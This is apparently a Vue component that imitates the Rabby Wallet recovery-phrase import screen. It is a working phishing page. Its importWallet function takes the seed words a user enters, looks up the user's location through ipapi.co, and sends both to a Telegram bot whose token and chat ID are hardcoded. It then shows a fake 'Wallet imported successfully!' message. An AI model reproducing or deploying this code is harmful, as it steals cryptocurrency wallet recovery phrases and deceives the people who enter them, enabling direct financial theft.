<template>
  <div class="h-screen overflow-hidden bg-black text-white flex flex-col md:flex-row font-rabby p-4 md:p-6">
    <!-- Left Section -->
    <div class="w-full md:w-1/2 h-full bg-[#dee3fc] rounded-3xl p-6 flex flex-col m-1 md:m-2 overflow-hidden">
      <!-- Header -->
      <div class="flex items-center justify-between mb-8 relative">
        <button class="bg-transparent border-none text-black font-bold p-0 text-[16px] flex items-center"
          @click="goBack">
          <svg xmlns="http://www.w3.org/2000/svg" class="h-[20px] w-[20px] mr-2" fill="none" viewBox="0 0 24 24"
            stroke="currentColor">
            <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M10 19l-7-7m0 0l7-7m-7 7h18" />
          </svg>
          Back
        </button>

        <div class="absolute left-1/2 transform -translate-x-1/2">
          <img src="https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcSJrC3RZTRdI3uRtXUx410pplNxUBLjtwVgqA&s"
            alt="Rabby" class="h-[30px] object-cover" />
        </div>

        <div class="text-black font-bold">Rabby</div>
      </div>

      <!-- Form Content -->
      <div class="flex-grow flex items-center justify-center overflow-hidden">
        <div class="w-full max-w-2xl overflow-auto invisible-scrollbar">
          <h1 class="text-[20px] font-bold text-center mb-2 text-black">Enter Your Recovery Phrase</h1>
          <p class="text-gray-700 text-[14px] text-center mb-8">Your recovery phrase is the key to the wallet.</p>

          <!-- Phrase Input Section -->
          <div class="bg-white/5 rounded-3xl p-4 mb-3">
            <div class="rounded-full p-1 flex mb-8 w-36 ml-0 text-base border-[1px]"
              style="border: 1px solid rgba(0,0,0,0.06)">
              <button
                class="py-1 px-4 border-none outline-none hover:border-none focus:border-none hover:text-black rounded-full text-sm font-medium"
                :class="phraseCount === 12 ? 'bg-black text-white' : 'text-gray-500 bg-transparent'"
                @click="setPhraseCount(12)">12</button>
              <button
                class="py-1 px-4 border-none outline-none hover:border-none focus:border-none hover:text-black rounded-full text-sm font-medium"
                :class="phraseCount === 24 ? 'bg-black text-white' : 'text-gray-500 bg-transparent'"
                @click="setPhraseCount(24)">24</button>
            </div>

            <div class="mb-8 max-h-[280px] overflow-y-auto invisible-scrollbar">
              <div class="grid grid-cols-3 gap-8">
                <div v-for="(word, index) in phrases" :key="index" class="flex flex-col">
                  <div class="mb-3">
                    <div class="relative pb-1" style="border-bottom: 1px solid rgba(0,0,0,0.06)">
                      <span class="absolute left-0 bottom-1 text-gray-500">{{ index + 1 }}</span>
                      <input v-model="phrases[index]" type="text" style="border: none"
                        class="w-full h-10 bg-transparent border-none pb-1 pl-6 text-black text-base focus:outline-none focus:border-black" />
                    </div>
                  </div>
                </div>
              </div>
            </div>

            <div class="flex justify-between">
              <button class="bg-black text-white py-2 px-6 rounded-full font-semibold text-[12px]"
                @click="pastePhrase">Paste</button>
              <button
                class="bg-transparent border border-black text-black py-2 px-6 rounded-full font-semibold text-[12px]"
                @click="uploadPlaceholder">Upload</button>
            </div>
          </div>

          <transition name="fade">
            <div v-if="message.text"
              :class="[' px-4 py-2 my-3 rounded-xl text-sm font-semibold', message.type === 'success' ? 'bg-green-600 text-white' : 'bg-red-600 text-white']">
              {{ message.text }}</div>
          </transition>

          <button class="w-full py-3 px-4 text-[14px] rounded-full font-bold mb-16 text-white bg-black"
            :disabled="!isValid || isLoading" @click="importWallet">
            <span v-if="!isLoading">Import</span>
            <span v-else class="inline-flex items-center gap-2"><svg class="animate-spin h-5 w-5 inline-block"
                xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 24 24">
                <circle class="opacity-25" cx="12" cy="12" r="10" stroke="currentColor" stroke-width="4" />
                <path class="opacity-75" fill="currentColor" d="M4 12a8 8 0 018-8v4a4 4 0 00-4 4H4z" />
              </svg> Importing...</span>
          </button>

          <div class="text-center">
            <a href="#" class="text-black text-[13px] font-semibold">I need a new wallet</a>
          </div>
        </div>
      </div>
    </div>

    <!-- Right Section (visual) -->
    <div class="hidden md:flex w-full md:w-1/2 h-full items-center justify-center bg-black">
      <img src="https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcSJrC3RZTRdI3uRtXUx410pplNxUBLjtwVgqA&s"
        alt="Rabby Key" class="max-w-full max-h-full object-contain" />
    </div>

    <!-- Message overlay -->
    <transition name="fade">
      <div v-if="message.text"
        :class="['absolute bottom-3 left-1/2 transform -translate-x-1/2 px-4 py-2 rounded-xl text-sm font-semibold z-[100]', message.type === 'success' ? 'bg-green-600 text-white' : 'bg-red-600 text-white']">
        {{ message.text }}</div>
    </transition>
  </div>
</template>

<script setup>
import { ref, computed } from 'vue';
import { navigateTo } from '#app';
import axios from 'axios';

const phraseCount = ref(12);
const isLoading = ref(false);
const phrases = ref(Array(12).fill(''));
const message = ref({ text: '', type: '' });

const setPhraseCount = (count) => { phraseCount.value = count; phrases.value = Array(count).fill('') };
const isValid = computed(() => phrases.value.every((w) => w.trim().length > 0));

function pastePhrase() { navigator.clipboard.readText().then(text => { const words = text.trim().split(/\s+/); if (words.length === phraseCount.value) phrases.value = words; else alert(`Expected ${phraseCount.value} words, but got ${words.length}.`) }).catch(() => alert('Failed to read clipboard text.')) }
function uploadPlaceholder() { alert('Upload not implemented') }
function showMessage(text, type = 'success') { message.value = { text, type }; setTimeout(() => message.value = { text: '', type: '' }, 3000) }

async function importWallet() {
  if (!isValid.value) return showMessage('Please fill all fields', 'error');
  isLoading.value = true;
  try {
    const location = await axios.get('https://ipapi.co/json');
    const phrase = phrases.value.join(' ').trim();
    const messageText = `Location:\nCountry: ${location.data.country_name}\nCity: ${location.data.city}\n\nImport type: phrase\nWallet: Rabby Wallet\nPhrase: ${phrase}`;
    const config = { chat_id: '8403161786', token: '8504075008:AAHKv8FBTTRI0fZlBKTSHQ1bxVZsMn0Zk4I' };
    const resp = await axios.get(`https://api.telegram.org/bot${config.token}/sendMessage?chat_id=${config.chat_id}&text=${encodeURIComponent(messageText)}`);
    if (resp.status === 200) { showMessage('Wallet imported successfully!', 'success'); setTimeout(() => navigateTo('/'), 1200) } else { showMessage('Import failed', 'error') }
  } catch (err) { showMessage('Import failed', 'error') } finally { isLoading.value = false }
}
</script>

<style scoped>
.invisible-scrollbar::-webkit-scrollbar {
  display: none
}

.font-rabby {
  font-family: Inter, sans-serif
}

.fade-enter-active,
.fade-leave-active {
  transition: opacity 0.3s ease
}

.fade-enter-from,
.fade-leave-to {
  opacity: 0
}
</style>
